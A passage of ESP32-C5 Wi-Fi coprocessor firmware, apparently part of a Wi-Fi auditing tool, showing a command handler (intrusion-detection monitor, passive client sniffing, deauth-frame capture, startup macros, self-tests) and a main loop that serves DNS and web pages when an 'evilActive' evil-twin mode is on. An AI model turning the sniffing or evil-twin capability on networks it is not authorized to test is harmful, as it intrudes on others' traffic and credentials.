        while (s_radarTask && millis()-t < 1000) delay(10);
        out->println("Radar stopped.");
    }
    else if (line=="wids") {
        if (s_widsTask) { out->println("WIDS already running. widsstop first."); }
        else {            memset(s_widsTrack, 0, sizeof(s_widsTrack));
            s_widsStop = false;
            if (!taskCreate(widsTaskFn, "wids", 6144, nullptr, 3, &s_widsTask)) return;
    taskRegAdd("wids", &s_widsTask, &s_widsStop, RES_PROMISCUOUS);
            out->println("WIDS started — monitoring for deauth flood, evil twin, beacon flood, probe flood, EAPOL injection.");
        }
    }
    else if (line=="widsstop") {
        s_widsStop = true;
        unsigned long t = millis();
        while (s_widsTask && millis()-t < 2000) delay(10);
        out->println("WIDS stopped.");
    }
    else if (line.startsWith("clientscan") || line == "clientscan") {
        // clientscan [sec=15]  — passive sniff all channels for client devices
        int sec = 15;
        if (line.length() > 11) sec = line.substring(11).toInt();
        if (sec < 5) sec = 5; if (sec > 120) sec = 120;
        if (s_cscanTask) {
            s_cscanStop = true;
            unsigned long t=millis(); while(s_cscanTask&&millis()-t<1000)delay(10);
        }
        s_cscanStop = false;
        uint32_t durMs = (uint32_t)sec * 1000;
        if (!taskCreate(cscanTaskFn, "cscan", 4096, (void*)(uintptr_t)durMs, 3, &s_cscanTask)) return;
        taskRegAdd("cscan", &s_cscanTask, &s_cscanStop, RES_PROMISCUOUS);
        char buf[48]; snprintf(buf, sizeof(buf), "Client scan started (%ds)...", sec);
        out->println(buf);
    }
    else if (line=="clientscanstop") {
        s_cscanStop = true;
        unsigned long t = millis(); while(s_cscanTask&&millis()-t<1000)delay(10);
        out->println("Done.");
    }
    else if (line=="tasks") {
        out->println("Active tasks:");
        taskRegStatus(out);
    }
    else if (line=="stopall") {
        stopAll(out);
    }
    else if (line.startsWith("macro ") || line == "macro") {
        // macro set <cmds>  — save startup macro (use \n to separate commands)
        // macro clear       — delete startup macro
        // macro show        — print current macro
        // macro run         — run current macro now
        String arg = line.length() > 6 ? line.substring(6) : "";
        arg.trim();
        if (arg.startsWith("set ")) {
            String cmds = arg.substring(4);
            // Replace literal \n with actual newlines
            cmds.replace("\\n", "\n");
            if (cmds.length() > MACRO_MAX_LEN) {
                out->println("Error: macro too long (max 512 chars)");
            } else {
                macroSave(cmds.c_str());
                char buf[48]; snprintf(buf, sizeof(buf), "Macro saved (%d chars).", cmds.length());
                out->println(buf);
            }
        } else if (arg == "clear") {
            macroClear();
            out->println("Macro cleared.");
        } else if (arg == "show") {
            String m = macroGet();
            if (m.length() == 0) out->println("(no macro set)");
            else { out->println("--- startup macro ---"); out->println(m); out->println("---"); }
        } else if (arg == "run") {
            String m = macroGet();
            if (m.length() == 0) out->println("(no macro set)");
            else macroRun(m.c_str());
        } else {
            out->println("Usage:");
            out->println("  macro set <cmd1>\\n<cmd2>  — save (\\n = newline)");
            out->println("  macro show                 — print current macro");
            out->println("  macro run                  — run now");
            out->println("  macro clear                — delete");
        }
    }
    else if (line=="ping")         { out->println("PONG"); }
    else if (line=="selftest") {
        // Smoke tests — verify core subsystems without radio
        int pass = 0, fail = 0;
        auto ok  = [&](const char *n){ LOG_printf(C_GREEN "  PASS %s\n" C_RESET, n); pass++; };
        auto err = [&](const char *n, const char *why){ LOG_printf(C_RED "  FAIL %s: %s\n" C_RESET, n, why); fail++; };

        LOG_printf(C_CYAN "[selftest] running...\n" C_RESET);

        // 1. CRC8
        { uint8_t d[] = {0x01, 0x02, 0x03};
          uint8_t c = c5_crc8(d, 3);
          c == c5_crc8(d, 3) ? ok("CRC8 deterministic") : err("CRC8", "not deterministic"); }

        // 2. Frame build/parse roundtrip
        { uint8_t pay[] = {0xAB, 0xCD};
          uint8_t f[16]; uint16_t n = c5_build_frame(f, 0x42, pay, 2);
          if (n >= 5 && f[0] == 0xAA && f[1] == 0x42 && f[2] == 2 && f[3] == 0xAB && f[4] == 0xCD)
              ok("frame build");
          else err("frame build", "bad output"); }

        // 3. Heap available
        { size_t free = heap_caps_get_free_size(MALLOC_CAP_DEFAULT);
          free > 50000 ? ok("heap >50KB") : err("heap", "low memory"); }

        // 4. WiFi driver alive
        { wifi_mode_t m; esp_wifi_get_mode(&m) == ESP_OK ? ok("WiFi driver") : err("WiFi driver", "esp_wifi_get_mode failed"); }

        // 5. BLE terminal connected
        { bleTerminalConnected() ? ok("BLE connected") : ok("BLE not connected (OK if USB)"); }

        LOG_printf(C_CYAN "[selftest] %d pass, %d fail\n" C_RESET, pass, fail);
        if (fail == 0) out->println("SELFTEST OK");
        else           out->println("SELFTEST FAIL");
    }
    else if (line=="reset")        { out->println("Restarting..."); delay(100); ESP.restart(); }
    else if (line.startsWith("txpower ")) {
        int8_t pwr = (int8_t)line.substring(8).toInt();
        esp_wifi_set_max_tx_power(pwr * 4);
        char buf[32]; snprintf(buf,sizeof(buf),"TX power set to %d dBm",pwr); out->println(buf);
    }
    else if (line=="pmftest") {
        out->println("Sniffing mgmt frames for 5s...");
        auto cb = [](void *buf, wifi_promiscuous_pkt_type_t type) {
            if (type != WIFI_PKT_MGMT) return;
            wifi_promiscuous_pkt_t *p = (wifi_promiscuous_pkt_t*)buf;
            uint8_t subtype = (p->payload[0] >> 4) & 0x0F;
            if (subtype == 0x0C) {
                LOG_printf(C_RED "  RX Deauth from %02X:%02X:%02X:%02X:%02X:%02X\n",
                    p->payload[10],p->payload[11],p->payload[12],
                    p->payload[13],p->payload[14],p->payload[15]);
            }
        };
        wifi_promiscuous_filter_t f = {.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT};
        esp_wifi_set_promiscuous_filter(&f);
        esp_wifi_set_promiscuous_rx_cb(cb);
        esp_wifi_set_promiscuous(true);
        delay(5000);
        esp_wifi_set_promiscuous(false);
        out->println("Done");
    }
    else                           { out->println("Unknown. Type 'help'"); }
}

// =====================================================================
// Setup / Loop
// =====================================================================
void setup() {
    Serial.begin(115200);
    hostSerial.begin(HOST_BAUD, SERIAL_8N1, HOST_RX_PIN, HOST_TX_PIN);
    WiFi.mode(WIFI_STA);
    WiFi.disconnect(true);

    c5_temp_init();  // init temperature sensor once at boot

    bleTerminalBegin("C5-WiFi6");
    bleTerminalSetCommandHandler(handleSerialCmd);

    // Reduce power consumption / heat
    setCpuFrequencyMhz(160);           // 160MHz sufficient, saves ~20% vs 240MHz
    esp_wifi_set_max_tx_power(60);     // 15dBm instead of default 20dBm

    // Wire binary protocol: S3 gửi C5-protocol frames qua BLE
    // handler nhận raw frame, parse và dispatch giống UART
    s_bleBinQueue = xQueueCreate(BLE_BIN_QUEUE_LEN, sizeof(BleBinFrame));

    bleTerminalSetBinaryHandler([](const uint8_t *frame, uint16_t flen) {
        // ONLY push to queue — never call dispatch() here (BLE task context)
        if (!s_bleBinQueue || flen < 5) return;
        uint16_t len = ((uint16_t)frame[1] << 8) | frame[2];
        if (len < 1 || flen < (uint16_t)(4 + len)) return;
        uint8_t crc_received = frame[3 + len];
        uint8_t crc_calc     = c5_crc8(frame + 1, 2 + len);
        if (crc_received != crc_calc) {
            uint8_t err = C5_ERR_CRC;
            uint8_t nack[6]; uint16_t n = c5_build_frame(nack, C5_RSP_NACK, &err, 1);
            bleTerminalSendRaw(nack, n);
            return;
        }
        BleBinFrame item;
        item.len = flen < BLE_BIN_FRAME_MAX ? flen : BLE_BIN_FRAME_MAX;
        memcpy(item.data, frame, item.len);
        xQueueSend(s_bleBinQueue, &item, 0); // non-blocking, drop if full
    });

    Serial.println("\nC5 WiFi6 coprocessor ready. Type 'help'");
    macroLoad();  // run startup macro if set
}

void loop() {
    if (evilActive) {
        if (dnsServer) dnsServer->processNextRequest();
        if (webServer) webServer->handleClient();
    }

    // Drain sniff queue → gửi packets về S3 host (TRƯỚC khi đọc UART S3 mới)
    sniffDrainQueue();

    // Drain BLE binary queue — dispatch frames received from S3 via BLE
    if (s_bleBinQueue) {
        BleBinFrame blf;
        while (xQueueReceive(s_bleBinQueue, &blf, 0) == pdTRUE) {
            if (blf.len >= 5) {
                uint8_t cmd  = blf.data[3];
                uint8_t plen = (uint8_t)(((((uint16_t)blf.data[1] << 8) | blf.data[2])) - 1);
                dispatch(cmd, blf.data + 4, plen, true); // viaBle=true
            }
        }
    }

    // UART S3
    uint8_t cmd, payload[C5_MAX_PAYLOAD], plen;
    if (readFrame(&cmd, payload, &plen) == 0) dispatch(cmd, payload, plen);

    // BLE — dequeue + xử lý
    bleTerminalPoll();

    // USB Serial terminal
    static String sbuf = "";
    while (Serial.available()) {
        char c = Serial.read();
        if (c == '\n' || c == '\r') {
            sbuf.trim();
            if (sbuf.length() > 0) {
                Serial.print("> "); Serial.println(sbuf);
                handleSerialCmd(sbuf);
                sbuf = "";
            }
        } else sbuf += c;
    }
    delay(1);
}
